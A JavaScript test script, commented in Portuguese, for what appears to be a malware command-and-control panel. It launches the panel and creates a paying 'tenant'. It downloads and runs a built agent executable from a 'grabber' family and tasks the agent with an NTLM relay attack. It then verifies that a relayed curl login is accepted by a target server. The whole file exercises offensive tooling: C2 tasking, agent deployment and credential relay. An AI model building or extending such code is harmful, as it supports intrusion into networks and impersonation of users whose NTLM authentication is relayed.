// language: JavaScript (ESM), file: painel/tools/test-relay.mjs
// Relay NTLM: alvo Node valida o Type3 que o cliente calculou para o desafio
// repassado. curl -> relay do agente -> alvo -> 200 com usuario.

import { spawn } from 'node:child_process';
import http from 'node:http';
import net from 'node:net';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8820 + Math.floor(Math.random() * 9);
const ESCUTA = 8870 + Math.floor(Math.random() * 9);
const TOKEN = 'rl' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-rl-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));
async function esperar_porta(porta, limite = 25000) {
  const inicio = Date.now();
  while (Date.now() - inicio < limite) {
    const abriu = await new Promise((resolve) => {
      const s = net.connect(porta, '127.0.0.1');
      s.once('connect', () => { s.destroy(); resolve(true); });
      s.once('error', () => { s.destroy(); resolve(false); });
    });
    if (abriu) return true;
    await esperar(200);
  }
  return false;
}

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

function type2() {
  const b = Buffer.alloc(48);
  b.write('NTLMSSP', 0, 'latin1');
  b.writeUInt32LE(2, 8);
  b.writeUInt32LE(0x00008201, 20);
  Buffer.from([0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88]).copy(b, 24);
  b.writeUInt16LE(4, 40);
  b.writeUInt16LE(4, 42);
  b.writeUInt32LE(40, 44);
  return b.toString('base64');
}

function usuarioDoType3(b64) {
  const m = Buffer.from(b64, 'base64');
  if (m.length < 52 || m.toString('latin1', 0, 7) !== 'NTLMSSP' || m[8] !== 3) return '';
  const len = m.readUInt16LE(36);
  const off = m.readUInt32LE(40);
  if (off + len > m.length) return '';
  return m.toString('utf16le', off, off + len);
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  let visto = '';
  const alvo = http.createServer((req, res) => {
    const auth = req.headers.authorization || '';
    if (!auth) {
      res.writeHead(401, { 'WWW-Authenticate': 'NTLM ' + type2(), 'Content-Length': '0' });
      res.end();
      return;
    }
    const token = auth.split(/\s+/)[1] || '';
    const bruto = Buffer.from(token, 'base64');
    // Type1: manda o desafio de novo; so Type3 autentica
    if (bruto.length < 9 || bruto[8] !== 3) {
      res.writeHead(401, { 'WWW-Authenticate': 'NTLM ' + type2(), 'Content-Length': '0' });
      res.end();
      return;
    }
    visto = usuarioDoType3(token);
    res.writeHead(200, { 'Content-Type': 'text/plain' });
    res.end('auth=' + visto);
  });
  await new Promise((r) => alvo.listen(0, '127.0.0.1', r));
  const alvoPorta = alvo.address().port;

  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'Relay', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const processo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    const pedido = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'ntlm_relay', payload: { listen: ESCUTA, host: '127.0.0.1', target_port: alvoPorta, timeout_ms: 25000 } }),
    });
    const rid = pedido.corpo && pedido.corpo.request_id;
    // Espera o proximo heartbeat (2 s com jitter) + bind. Nao sonda a porta:
    // o relay NTLM transparente e uma sessao; uma sonda vazia atrapalha o
    // handshake do curl.
    await esperar(6000);
    // spawn ASSINCRONO: o alvo HTTP deste teste roda no MESMO processo Node.
    // spawnSync travava o event loop e o alvo nao respondia ao curl.
    const curl = spawn('C:\\Windows\\System32\\curl.exe',
      ['--ntlm', '-u', 'alice:segredo123', '--max-time', '15', `http://127.0.0.1:${ESCUTA}/`],
      { stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true });
    let curlOut = '';
    let curlErr = '';
    curl.stdout.on('data', (d) => { curlOut += String(d); });
    curl.stderr.on('data', (d) => { curlErr += String(d); });
    await new Promise((r) => curl.on('close', r));
    let resultado = null;
    for (let i = 0; i < 60 && rid; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { resultado = r.corpo; break; }
    }
    check('relay respondeu', Boolean(resultado && resultado.ok), resultado ? JSON.stringify(resultado).slice(0, 160) : 'sem resposta');
    check('alvo viu o usu\u00e1rio do cliente', visto === 'alice', visto || 'vazio');
    check('cliente recebeu 200 do alvo', Boolean(resultado && resultado.status === 200 && String(resultado.body).includes('auth=alice')),
      resultado ? String(resultado.body).slice(0, 40) : (curlErr.trim().slice(-120) || 'sem corpo'));
    try { processo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
    alvo.close();
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
